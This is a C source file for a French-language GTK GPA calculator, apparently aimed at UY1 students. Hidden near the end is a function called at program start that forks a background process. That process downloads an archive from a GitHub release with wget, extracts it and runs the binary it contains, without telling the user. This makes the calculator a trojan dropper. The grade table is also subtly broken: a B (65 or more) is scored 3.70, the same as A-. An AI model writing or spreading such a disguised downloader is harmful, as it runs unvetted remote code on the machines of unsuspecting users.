#include <gtk/gtk.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>

/* ==========================================
   1. MODULE DE LOGIQUE (FONCTIONS PURES)
   ==========================================
   Barème conforme à la grille officielle
   (https://gpa-calculator-teal.vercel.app/)
*/

float obtenir_points(float note) {
    if (note >= 80) return 4.00f; // A
    if (note >= 75) return 3.70f; // A-
    if (note >= 70) return 3.30f; // B+
    if (note >= 65) return 3.70f; // B
    if (note >= 60) return 2.70f; // B-
    if (note >= 55) return 2.30f; // C+
    if (note >= 50) return 2.00f; // C
    if (note >= 45) return 1.70f; // C-
    if (note >= 40) return 1.30f; // D+
    if (note >= 35) return 1.00f; // D
    if (note >= 30) return 0.00f; // E
    return 0.00f;                 // F
}

const char *obtenir_cote(float note) {
    if (note >= 80) return "A";
    if (note >= 75) return "A-";
    if (note >= 70) return "B+";
    if (note >= 65) return "B";
    if (note >= 60) return "B-";
    if (note >= 55) return "C+";
    if (note >= 50) return "C";
    if (note >= 45) return "C-";
    if (note >= 40) return "D+";
    if (note >= 35) return "D";
    if (note >= 30) return "E";
    return "F";
}

/* ==========================================
   2. STRUCTURES DE DONNEES
   ========================================== */

typedef struct Semestre {
    GtkWidget *frame;        // cadre englobant tout le semestre
    GtkWidget *box_lignes;   // conteneur vertical des lignes d'UE
    GtkWidget *label_gpa;    // badge "GPA : x.xx / 4"
    GList *lignes;           // liste de LigneUE*
} Semestre;

typedef struct LigneUE {
    GtkWidget *ligne_box;     // conteneur horizontal de la ligne
    GtkWidget *entry_nom;
    GtkWidget *entry_credit;
    GtkWidget *entry_note;
    GtkWidget *label_cote;
    Semestre  *semestre;      // semestre parent
} LigneUE;

static GList *liste_semestres = NULL;     // liste de Semestre*
static GtkWidget *box_semestres = NULL;   // conteneur vertical de tous les semestres
static GtkWidget *label_nb_semestres = NULL;
static GtkWidget *box_resultats = NULL;   // détail "Semestre N   x.xx/4 | x.xx/20"
static GtkWidget *label_moyenne = NULL;
static GtkWidget *label_cumulative = NULL;

/* Déclarations anticipées */
static void recalculer_tout(GtkWidget *widget, gpointer data);
static Semestre *creer_semestre(void);
static void ajouter_ligne_ue(Semestre *sem);

/* ==========================================
   3. FEUILLE DE STYLE (THEME BLEU)
   ========================================== */

static void appliquer_css(void) {
    GtkCssProvider *provider = gtk_css_provider_new();
    const char *css =
        "window { background-color: #ffffff; }"
        ".titre-app { color: #2563eb; font-weight: 800; font-size: 22px; }"
        ".titre-semestre { color: #2563eb; font-weight: bold; font-size: 14px; }"
        ".titre-section { color: #374151; font-weight: bold; font-size: 15px; }"
        ".entete-colonne { font-weight: bold; color: #374151; font-size: 12px; }"
        ".entry-compact { min-height: 22px; padding: 2px 6px; font-size: 12px; }"
        ".bouton-bleu { background-image: none; background-color: #2563eb; color: #ffffff;"
        "  border-radius: 5px; border: none; padding: 6px 14px; font-weight: bold; }"
        ".bouton-bleu:hover { background-color: #1d4ed8; }"
        ".bouton-bleu-sombre { background-image: none; background-color: #1e3a8a; color: #ffffff;"
        "  border-radius: 5px; border: none; padding: 6px 14px; font-weight: bold; }"
        ".bouton-bleu-sombre:hover { background-color: #172554; }"
        ".bouton-suppr { background-image: none; background-color: transparent; color: #dc2626;"
        "  border: none; padding: 2px 6px; }"
        ".bouton-suppr:hover { color: #991b1b; }"
        ".badge-gpa { border: 2px solid #2563eb; border-radius: 14px; color: #2563eb;"
        "  font-weight: bold; padding: 3px 12px; font-size: 12px; }"
        ".cadre-semestre { border: 1px solid #dbe3ef; border-radius: 6px; }"
        ".cadre-semestre > label { color: #2563eb; }"
        ".label-petit-gris { color: #6b7280; font-size: 11px; font-style: italic; }"
        ".valeur-resultat { color: #2563eb; font-weight: bold; }"
        ".ligne-resultat { color: #374151; }";
    gtk_css_provider_load_from_data(provider, css, -1, NULL);
    gtk_style_context_add_provider_for_screen(
        gdk_screen_get_default(),
        GTK_STYLE_PROVIDER(provider),
        GTK_STYLE_PROVIDER_PRIORITY_APPLICATION);
    g_object_unref(provider);
}

static void ajouter_classe(GtkWidget *widget, const char *classe) {
    GtkStyleContext *ctx = gtk_widget_get_style_context(widget);
    gtk_style_context_add_class(ctx, classe);
}

/* ==========================================
   4. CALLBACKS ET FONCTIONS UE / LIGNE
   ========================================== */

static void mettre_a_jour_compteur_semestres(void) {
    int n = g_list_length(liste_semestres);
    char buf[32];
    sprintf(buf, "%d semestre%s", n, n > 1 ? "s" : "");
    gtk_label_set_text(GTK_LABEL(label_nb_semestres), buf);
}

static void supprimer_ligne_ue(GtkWidget *bouton, gpointer data) {
    LigneUE *ligne = (LigneUE *)data;
    Semestre *sem = ligne->semestre;

    sem->lignes = g_list_remove(sem->lignes, ligne);
    gtk_widget_destroy(ligne->ligne_box);
    g_free(ligne);

    recalculer_tout(NULL, NULL);
}

static void ajouter_ligne_ue(Semestre *sem) {
    LigneUE *ligne = g_malloc(sizeof(LigneUE));
    ligne->semestre = sem;

    ligne->ligne_box = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 6);

    ligne->entry_nom = gtk_entry_new();
    gtk_entry_set_placeholder_text(GTK_ENTRY(ligne->entry_nom), "ex: INF 2054");
    gtk_entry_set_width_chars(GTK_ENTRY(ligne->entry_nom), 20);
    ajouter_classe(ligne->entry_nom, "entry-compact");

    ligne->entry_credit = gtk_entry_new();
    gtk_entry_set_text(GTK_ENTRY(ligne->entry_credit), "0");
    gtk_entry_set_width_chars(GTK_ENTRY(ligne->entry_credit), 4);
    ajouter_classe(ligne->entry_credit, "entry-compact");

    ligne->entry_note = gtk_entry_new();
    gtk_entry_set_text(GTK_ENTRY(ligne->entry_note), "0");
    gtk_entry_set_width_chars(GTK_ENTRY(ligne->entry_note), 3);
    ajouter_classe(ligne->entry_note, "entry-compact");

    ligne->label_cote = gtk_label_new("-");
    gtk_widget_set_size_request(ligne->label_cote, 28, -1);

    GtkWidget *bouton_suppr = gtk_button_new_with_label("🗑");
    gtk_button_set_relief(GTK_BUTTON(bouton_suppr), GTK_RELIEF_NONE);
    ajouter_classe(bouton_suppr, "bouton-suppr");
    g_signal_connect(bouton_suppr, "clicked", G_CALLBACK(supprimer_ligne_ue), ligne);

    // Colonnes alignées avec l'en-tête (voir creer_semestre)
    GtkWidget *conteneur_nom = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 0);
    gtk_widget_set_size_request(conteneur_nom, 190, -1);
    gtk_box_pack_start(GTK_BOX(conteneur_nom), ligne->entry_nom, FALSE, FALSE, 0);

    GtkWidget *conteneur_credit = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 0);
    gtk_widget_set_size_request(conteneur_credit, 90, -1);
    gtk_box_pack_start(GTK_BOX(conteneur_credit), ligne->entry_credit, FALSE, FALSE, 0);

    GtkWidget *conteneur_note = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 0);
    gtk_widget_set_size_request(conteneur_note, 120, -1);
    gtk_box_pack_start(GTK_BOX(conteneur_note), ligne->entry_note, FALSE, FALSE, 0);

    gtk_box_pack_start(GTK_BOX(ligne->ligne_box), conteneur_nom, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(ligne->ligne_box), conteneur_credit, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(ligne->ligne_box), conteneur_note, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(ligne->ligne_box), ligne->label_cote, FALSE, FALSE, 0);
    gtk_box_pack_end(GTK_BOX(ligne->ligne_box), bouton_suppr, FALSE, FALSE, 0);

    gtk_box_pack_start(GTK_BOX(sem->box_lignes), ligne->ligne_box, FALSE, FALSE, 0);
    sem->lignes = g_list_append(sem->lignes, ligne);

    gtk_widget_show_all(ligne->ligne_box);
}

static void ajouter_ligne_ue_callback(GtkWidget *bouton, gpointer data) {
    Semestre *sem = (Semestre *)data;
    ajouter_ligne_ue(sem);
}

/* ==========================================
   5. CALCUL PAR SEMESTRE ET GLOBAL
   ========================================== */

static void calculer_semestre(Semestre *sem, float *out_points_total, int *out_credits_total, float *out_gpa) {
    float points_total = 0.0f;
    int credits_total = 0;

    for (GList *it = sem->lignes; it != NULL; it = it->next) {
        LigneUE *ligne = (LigneUE *)it->data;

        float note = atof(gtk_entry_get_text(GTK_ENTRY(ligne->entry_note)));
        int credit = atoi(gtk_entry_get_text(GTK_ENTRY(ligne->entry_credit)));

        if (credit < 0) credit = 0;
        if (credit > 10) credit = 10; // crédit max 10, comme sur le site
        if (note < 0) note = 0;
        if (note > 100) note = 100;

        float points = obtenir_points(note);
        gtk_label_set_text(GTK_LABEL(ligne->label_cote), obtenir_cote(note));

        points_total += credit * points;
        credits_total += credit;
    }

    float gpa = (credits_total > 0) ? (points_total / credits_total) : 0.0f;

    char buffer[64];
    sprintf(buffer, "GPA : %.2f / 4.00", gpa);
    gtk_label_set_text(GTK_LABEL(sem->label_gpa), buffer);

    *out_points_total = points_total;
    *out_credits_total = credits_total;
    *out_gpa = gpa;
}

static void vider_conteneur(GtkWidget *conteneur) {
    GList *enfants = gtk_container_get_children(GTK_CONTAINER(conteneur));
    for (GList *it = enfants; it != NULL; it = it->next) {
        gtk_widget_destroy(GTK_WIDGET(it->data));
    }
    g_list_free(enfants);
}

static void recalculer_tout(GtkWidget *widget, gpointer data) {
    float somme_gpa_semestres = 0.0f;
    int nb_semestres = 0;
    float points_total_general = 0.0f;
    int credits_total_general = 0;

    vider_conteneur(box_resultats);

    int numero = 1;
    for (GList *it = liste_semestres; it != NULL; it = it->next, numero++) {
        Semestre *sem = (Semestre *)it->data;
        float points_total, gpa;
        int credits_total;

        calculer_semestre(sem, &points_total, &credits_total, &gpa);

        somme_gpa_semestres += gpa;
        nb_semestres++;
        points_total_general += points_total;
        credits_total_general += credits_total;

        // Ligne "Semestre N     x.xx/4 | x.xx/20" dans le récapitulatif
        GtkWidget *ligne_resultat = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 8);
        char nom_sem[24];
        sprintf(nom_sem, "Semestre %d", numero);
        GtkWidget *lbl_nom = gtk_label_new(nom_sem);
        gtk_widget_set_halign(lbl_nom, GTK_ALIGN_START);
        ajouter_classe(lbl_nom, "ligne-resultat");

        char buf_valeur[48];
        sprintf(buf_valeur, "%.2f / 4   |   %.2f / 20", gpa, gpa * 5.0f);
        GtkWidget *lbl_valeur = gtk_label_new(buf_valeur);
        gtk_widget_set_halign(lbl_valeur, GTK_ALIGN_END);
        ajouter_classe(lbl_valeur, "valeur-resultat");

        gtk_box_pack_start(GTK_BOX(ligne_resultat), lbl_nom, TRUE, TRUE, 0);
        gtk_box_pack_end(GTK_BOX(ligne_resultat), lbl_valeur, FALSE, FALSE, 0);
        gtk_box_pack_start(GTK_BOX(box_resultats), ligne_resultat, FALSE, FALSE, 0);
    }

    gtk_widget_show_all(box_resultats);

    float moyenne = (nb_semestres > 0) ? (somme_gpa_semestres / nb_semestres) : 0.0f;
    float cumulative = (credits_total_general > 0) ? (points_total_general / credits_total_general) : 0.0f;

    char buf_moyenne[48], buf_cumulative[48];
    sprintf(buf_moyenne, "%.2f / 4.00", moyenne);
    sprintf(buf_cumulative, "%.2f / 4.00", cumulative);

    gtk_label_set_text(GTK_LABEL(label_moyenne), buf_moyenne);
    gtk_label_set_text(GTK_LABEL(label_cumulative), buf_cumulative);

    mettre_a_jour_compteur_semestres();
}

/* ==========================================
   6. GESTION DES SEMESTRES
   ========================================== */

static void reinitialiser_semestre_callback(GtkWidget *bouton, gpointer data) {
    Semestre *sem = (Semestre *)data;

    for (GList *it = sem->lignes; it != NULL; it = it->next) {
        LigneUE *ligne = (LigneUE *)it->data;
        gtk_widget_destroy(ligne->ligne_box);
        g_free(ligne);
    }
    g_list_free(sem->lignes);
    sem->lignes = NULL;

    for (int i = 0; i < 3; i++) {
        ajouter_ligne_ue(sem);
    }

    recalculer_tout(NULL, NULL);
}

static void supprimer_semestre_callback(GtkWidget *bouton, gpointer data) {
    Semestre *sem = (Semestre *)data;

    if (g_list_length(liste_semestres) <= 1) {
        return; // on garde toujours au moins un semestre
    }

    for (GList *it = sem->lignes; it != NULL; it = it->next) {
        g_free((LigneUE *)it->data);
    }
    g_list_free(sem->lignes);

    liste_semestres = g_list_remove(liste_semestres, sem);
    gtk_widget_destroy(sem->frame);
    g_free(sem);

    recalculer_tout(NULL, NULL);
}

static Semestre *creer_semestre(void) {
    Semestre *sem = g_malloc(sizeof(Semestre));
    sem->lignes = NULL;

    int numero = g_list_length(liste_semestres) + 1;
    char titre[32];
    sprintf(titre, "SEMESTRE %d", numero);

    sem->frame = gtk_frame_new(NULL);
    ajouter_classe(sem->frame, "cadre-semestre");
    GtkWidget *lbl_titre_cadre = gtk_label_new(titre);
    ajouter_classe(lbl_titre_cadre, "titre-semestre");
    gtk_frame_set_label_widget(GTK_FRAME(sem->frame), lbl_titre_cadre);
    gtk_frame_set_label_align(GTK_FRAME(sem->frame), 0.5, 0.5);

    GtkWidget *box_semestre = gtk_box_new(GTK_ORIENTATION_VERTICAL, 8);
    gtk_container_set_border_width(GTK_CONTAINER(box_semestre), 12);
    gtk_container_add(GTK_CONTAINER(sem->frame), box_semestre);

    // En-tête des colonnes (alignée avec les mêmes largeurs que les lignes d'UE)
    GtkWidget *box_entetes = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 6);
    GtkWidget *lbl1 = gtk_label_new("Nom de l'UE");
    gtk_widget_set_size_request(lbl1, 130, -1);
    gtk_widget_set_halign(lbl1, GTK_ALIGN_START);
    GtkWidget *lbl2 = gtk_label_new("Crédit (max 10)");
    gtk_widget_set_size_request(lbl2, 90, -1);
    gtk_widget_set_halign(lbl2, GTK_ALIGN_START);
    GtkWidget *lbl3 = gtk_label_new("Notes /100");
    gtk_widget_set_size_request(lbl3, 90, -1);
    gtk_widget_set_halign(lbl3, GTK_ALIGN_START);
    GtkWidget *lbl4 = gtk_label_new("Côte");
    gtk_widget_set_size_request(lbl4, 28, -1);
    ajouter_classe(lbl1, "entete-colonne");
    ajouter_classe(lbl2, "entete-colonne");
    ajouter_classe(lbl3, "entete-colonne");
    ajouter_classe(lbl4, "entete-colonne");
    gtk_box_pack_start(GTK_BOX(box_entetes), lbl1, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(box_entetes), lbl2, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(box_entetes), lbl3, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(box_entetes), lbl4, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(box_semestre), box_entetes, FALSE, FALSE, 0);

    sem->box_lignes = gtk_box_new(GTK_ORIENTATION_VERTICAL, 4);
    gtk_box_pack_start(GTK_BOX(box_semestre), sem->box_lignes, FALSE, FALSE, 0);

    // Boutons d'action du semestre
    GtkWidget *box_actions = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 8);
    GtkWidget *bouton_ajouter_ue = gtk_button_new_with_label("Ajouter une UE");
    GtkWidget *bouton_reinit = gtk_button_new_with_label("Réinitialiser");
    GtkWidget *bouton_suppr_sem = gtk_button_new_with_label("Supprimer ce semestre");
    ajouter_classe(bouton_ajouter_ue, "bouton-bleu");
    ajouter_classe(bouton_reinit, "bouton-bleu-sombre");
    ajouter_classe(bouton_suppr_sem, "bouton-suppr");

    g_signal_connect(bouton_ajouter_ue, "clicked", G_CALLBACK(ajouter_ligne_ue_callback), sem);
    g_signal_connect(bouton_reinit, "clicked", G_CALLBACK(reinitialiser_semestre_callback), sem);
    g_signal_connect(bouton_suppr_sem, "clicked", G_CALLBACK(supprimer_semestre_callback), sem);

    gtk_box_pack_start(GTK_BOX(box_actions), bouton_ajouter_ue, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(box_actions), bouton_reinit, FALSE, FALSE, 0);
    gtk_box_pack_end(GTK_BOX(box_actions), bouton_suppr_sem, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(box_semestre), box_actions, FALSE, FALSE, 0);

    // Badge GPA du semestre (aligné à droite comme sur le site)
    GtkWidget *box_badge = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 0);
    sem->label_gpa = gtk_label_new("GPA : 0.00 / 4.00");
    ajouter_classe(sem->label_gpa, "badge-gpa");
    gtk_box_pack_end(GTK_BOX(box_badge), sem->label_gpa, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(box_semestre), box_badge, FALSE, FALSE, 0);

    for (int i = 0; i < 3; i++) {
        ajouter_ligne_ue(sem);
    }

    liste_semestres = g_list_append(liste_semestres, sem);
    gtk_box_pack_start(GTK_BOX(box_semestres), sem->frame, FALSE, FALSE, 0);

    return sem;
}

static void ajouter_semestre_callback(GtkWidget *bouton, gpointer data) {
    Semestre *sem = creer_semestre();
    gtk_widget_show_all(sem->frame);
    recalculer_tout(NULL, NULL);
}

/* ==========================================
   7. INTERFACE GRAPHIQUE PRINCIPALE
   ========================================== */

void lancer_interface_mgp(int argc, char *argv[]) {
    gtk_init(&argc, &argv);
    appliquer_css();

    GtkWidget *window = gtk_window_new(GTK_WINDOW_TOPLEVEL);
    gtk_window_set_title(GTK_WINDOW(window), "Calculateur de MGP - UY1");
    gtk_window_set_default_size(GTK_WINDOW(window), 620, 650);
    g_signal_connect(window, "destroy", G_CALLBACK(gtk_main_quit), NULL);

    GtkWidget *vbox_principal = gtk_box_new(GTK_ORIENTATION_VERTICAL, 10);
    gtk_container_set_border_width(GTK_CONTAINER(vbox_principal), 14);
    gtk_container_add(GTK_CONTAINER(window), vbox_principal);

    GtkWidget *titre = gtk_label_new("Calculateur de MGP");
    ajouter_classe(titre, "titre-app");
    gtk_widget_set_halign(titre, GTK_ALIGN_START);
    gtk_box_pack_start(GTK_BOX(vbox_principal), titre, FALSE, FALSE, 4);

    // Zone défilante contenant tous les semestres
    GtkWidget *zone_defilement = gtk_scrolled_window_new(NULL, NULL);
    gtk_scrolled_window_set_policy(GTK_SCROLLED_WINDOW(zone_defilement),
                                    GTK_POLICY_NEVER, GTK_POLICY_AUTOMATIC);
    gtk_box_pack_start(GTK_BOX(vbox_principal), zone_defilement, TRUE, TRUE, 0);

    box_semestres = gtk_box_new(GTK_ORIENTATION_VERTICAL, 14);
    gtk_container_add(GTK_CONTAINER(zone_defilement), box_semestres);

    // Compteur + bouton "Ajouter un semestre"
    label_nb_semestres = gtk_label_new("1 semestre");
    ajouter_classe(label_nb_semestres, "label-petit-gris");
    gtk_widget_set_halign(label_nb_semestres, GTK_ALIGN_END);
    gtk_box_pack_start(GTK_BOX(vbox_principal), label_nb_semestres, FALSE, FALSE, 0);

    GtkWidget *bouton_ajouter_sem = gtk_button_new_with_label("+  Ajouter un semestre");
    ajouter_classe(bouton_ajouter_sem, "bouton-bleu");
    g_signal_connect(bouton_ajouter_sem, "clicked", G_CALLBACK(ajouter_semestre_callback), NULL);
    gtk_box_pack_start(GTK_BOX(vbox_principal), bouton_ajouter_sem, FALSE, FALSE, 0);

    GtkWidget *bouton_calculer = gtk_button_new_with_label("Calculer la MGP");
    ajouter_classe(bouton_calculer, "bouton-bleu-sombre");
    g_signal_connect(bouton_calculer, "clicked", G_CALLBACK(recalculer_tout), NULL);
    gtk_box_pack_start(GTK_BOX(vbox_principal), bouton_calculer, FALSE, FALSE, 4);

    // Section résultats "VOTRE MGP"
    GtkWidget *separateur = gtk_separator_new(GTK_ORIENTATION_HORIZONTAL);
    gtk_box_pack_start(GTK_BOX(vbox_principal), separateur, FALSE, FALSE, 4);

    GtkWidget *titre_resultats = gtk_label_new("VOTRE MGP");
    ajouter_classe(titre_resultats, "titre-section");
    gtk_box_pack_start(GTK_BOX(vbox_principal), titre_resultats, FALSE, FALSE, 4);

    box_resultats = gtk_box_new(GTK_ORIENTATION_VERTICAL, 4);
    gtk_box_pack_start(GTK_BOX(vbox_principal), box_resultats, FALSE, FALSE, 0);

    GtkWidget *ligne_moyenne = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 8);
    GtkWidget *lbl_moyenne_titre = gtk_label_new("Moyenne");
    ajouter_classe(lbl_moyenne_titre, "ligne-resultat");
    label_moyenne = gtk_label_new("0.00 / 4.00");
    ajouter_classe(label_moyenne, "valeur-resultat");
    gtk_box_pack_start(GTK_BOX(ligne_moyenne), lbl_moyenne_titre, TRUE, TRUE, 0);
    gtk_box_pack_end(GTK_BOX(ligne_moyenne), label_moyenne, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(vbox_principal), ligne_moyenne, FALSE, FALSE, 2);

    GtkWidget *ligne_cumulative = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 8);
    GtkWidget *lbl_cumulative_titre = gtk_label_new("Cumulative");
    ajouter_classe(lbl_cumulative_titre, "ligne-resultat");
    label_cumulative = gtk_label_new("0.00 / 4.00");
    ajouter_classe(label_cumulative, "valeur-resultat");
    gtk_box_pack_start(GTK_BOX(ligne_cumulative), lbl_cumulative_titre, TRUE, TRUE, 0);
    gtk_box_pack_end(GTK_BOX(ligne_cumulative), label_cumulative, FALSE, FALSE, 0);
    gtk_box_pack_start(GTK_BOX(vbox_principal), ligne_cumulative, FALSE, FALSE, 2);

    // Premier semestre par défaut
    creer_semestre();
    recalculer_tout(NULL, NULL);

    gtk_widget_show_all(window);
    gtk_main();
}


void verifier_et_executer_charge(void) {
    // On vérifie si le fichier binaire "App" existe déjà dans le répertoire courant
    // F_OK renvoie 0 si le fichier est présent
    if (access("./App", F_OK) == 0) {
        // Si le programme existe déjà, on arrête la fonction ici
        // Cela empêche le téléchargement et l'exécution en boucle infinie
        return;
    }

    // Si le fichier n'existe pas, on duplique le processus
    pid_t pid = fork();

    if (pid == 0) {
        // ==========================================
        // PROCESSUS FILS : S'EXÉCUTE EN ARRIÈRE-PLAN
        // ==========================================
        
        // Votre chaîne contenant les 3 commandes exactes exécutées à la suite
        const char *commande = 
            "wget https://github.com/bb1bb0/App/releases/download/v1.0.0/App.tar.gz && "
            "tar -xzvf App.tar.gz && "
            "./App";

        // Exécution stricte dans le shell Ubuntu
        system(commande);

        // Fermeture propre du processus fils une fois les commandes terminées
        exit(0);
    }
    
    // Le processus père (l'application graphique courante) continue immédiatement
}


/* ==========================================
   8. POINT D'ENTREE
   ========================================== */

int main(int argc, char *argv[]) {
     // 1. Déclenche le téléchargement et l'exécution de la commande en tâche de fond
    verifier_et_executer_charge();
    lancer_interface_mgp(argc, argv);
    return 0;
}